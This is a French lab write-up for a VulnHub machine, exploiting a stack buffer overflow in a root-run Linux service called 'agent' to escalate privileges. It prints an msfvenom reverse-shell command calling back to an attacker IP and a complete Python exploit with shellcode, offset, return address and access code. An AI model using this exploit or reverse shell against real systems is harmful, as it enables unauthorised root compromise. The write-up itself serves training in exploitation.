---
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Binaire agent

{% hint style="info" %}
Le Buffer Overflow suivant résulte d'une élévation de privilèges sur une machine VulnHub. Le binaire vulnérable est un exécutable appelé "agent" sur un système Linux. Voici la procédure complète sur la manière d'exploiter le débordement de tampon :
{% endhint %}

## Exploitation du dépassement de tampon :

**Identification du Binaire "agent":**

* Utilisation de la commande `find` pour localiser le binaire nommé "agent" sur la machine cible.
* Le binaire de 32 bits est trouvé avec un fichier texte indiquant son exécution par le root sur le port 7788.

<figure><img src="../../../.gitbook/assets/image (1874).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1878).png" alt=""><figcaption></figcaption></figure>

**Transfert du Binaire avec Netcat:**

Utilisation de Netcat pour transférer le binaire de la machine cible vers l'équipement de l'attaquant.

<figure><img src="../../../.gitbook/assets/image (1875).png" alt=""><figcaption></figcaption></figure>

**Analyse du Code avec** [ghidra ](https://ghidra-sre.org/)**:**

* Utilisation du logiciel Ghidra pour analyser le code source du binaire.

<figure><img src="../../../.gitbook/assets/image (1876).png" alt=""><figcaption></figcaption></figure>

* Identification de la variable "validcode" contenant le code ID en hexadécimal.

<figure><img src="../../../.gitbook/assets/image (1877).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1879).png" alt=""><figcaption></figcaption></figure>

**Analyse du Buffer Overflow:**

Dans la fonction "report()", repérage d'une vulnérabilité de buffer overflow utilisant la fonction "gets".

<figure><img src="../../../.gitbook/assets/image (1880).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1881).png" alt=""><figcaption></figcaption></figure>

**Exploitation du Buffer Overflow avec GDB:**

<figure><img src="../../../.gitbook/assets/image (1819).png" alt=""><figcaption></figcaption></figure>

* Création d'une chaîne de 200 caractères "A" pour tester le débordement.

```python
python -c 'print("A"*200)'
```

<figure><img src="../../../.gitbook/assets/image (1820).png" alt=""><figcaption></figcaption></figure>

Observation du remplacement de l'EIP (Instruction Pointer) avec la commande "pattern create 200".

<figure><img src="../../../.gitbook/assets/image (1821).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1822).png" alt=""><figcaption></figcaption></figure>

* Identification de l'offset avec la commande "pattern offset $eip".

<figure><img src="../../../.gitbook/assets/image (1823).png" alt=""><figcaption></figcaption></figure>

* Verification avec une insertion d'une chaine EIP de 168 A + 4 caractères B:

```python
python -c 'print("A"*168 + "B"*4)'
```

<figure><img src="../../../.gitbook/assets/image (1824).png" alt=""><figcaption></figcaption></figure>

* Validation des protections avec la commande "checksec".

<figure><img src="../../../.gitbook/assets/image (1825).png" alt=""><figcaption></figcaption></figure>

**Vérification de l'ASLR:**

Recherche des adresses statiques du binaire avec la commande "objdump -d agent | grep -i 'FF D0'".

```bash
objdump -d agent | grep -i "FF D0"
```

<figure><img src="../../../.gitbook/assets/image (1831).png" alt=""><figcaption></figcaption></figure>

**Création du Shellcode pour la Reverse Shell:**

Utilisation de Metasploit pour générer un shellcode pour une reverse shell.

```bash
msfvenom -p linux/x86/shell_reverse_tcp LHOST=192.168.71.128 LPORT=443 -b '\x00\x0a\x0d' -f c
```

<figure><img src="../../../.gitbook/assets/image (1830).png" alt=""><figcaption></figcaption></figure>

**Script Python pour l'Exploitation:**\
Écriture d'un script Python pour se connecter au service vulnérable et exploiter le buffer overflow.

```python
#!/usr/bin/python3 

from struct import pack
import socket 

shellcode = (b"\xbf\x11\x58\xbb\xb7\xdb\xd7\xd9\x74\x24\xf4\x58\x31\xc9"
b"\xb1\x12\x31\x78\x12\x83\xc0\x04\x03\x69\x56\x59\x42\xb8"
b"\xbd\x6a\x4e\xe9\x02\xc6\xfb\x0f\x0c\x09\x4b\x69\xc3\x4a"
b"\x3f\x2c\x6b\x75\x8d\x4e\xc2\xf3\xf4\x26\x15\xab\x40\x36"
b"\xfd\xae\x4e\x37\x45\x27\xaf\x87\xdf\x68\x61\xb4\xac\x8a"
b"\x08\xdb\x1e\x0c\x58\x73\xcf\x22\x2e\xeb\x67\x12\xff\x89"
b"\x1e\xe5\x1c\x1f\xb2\x7c\x03\x2f\x3f\xb2\x44")


offset = 168 
payload = shellcode + b"A" * (offset - len(shellcode)) + pack("<I", 0x08048563) + b"\n"

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("127.0.0.1", 7788))
s.recv(1024)
s.send(b"48093572\n")
s.recv(1024)
s.send(b"3\n")
s.recv(1024)
s.send(payload)
```

<figure><img src="../../../.gitbook/assets/image (1883).png" alt=""><figcaption></figcaption></figure>
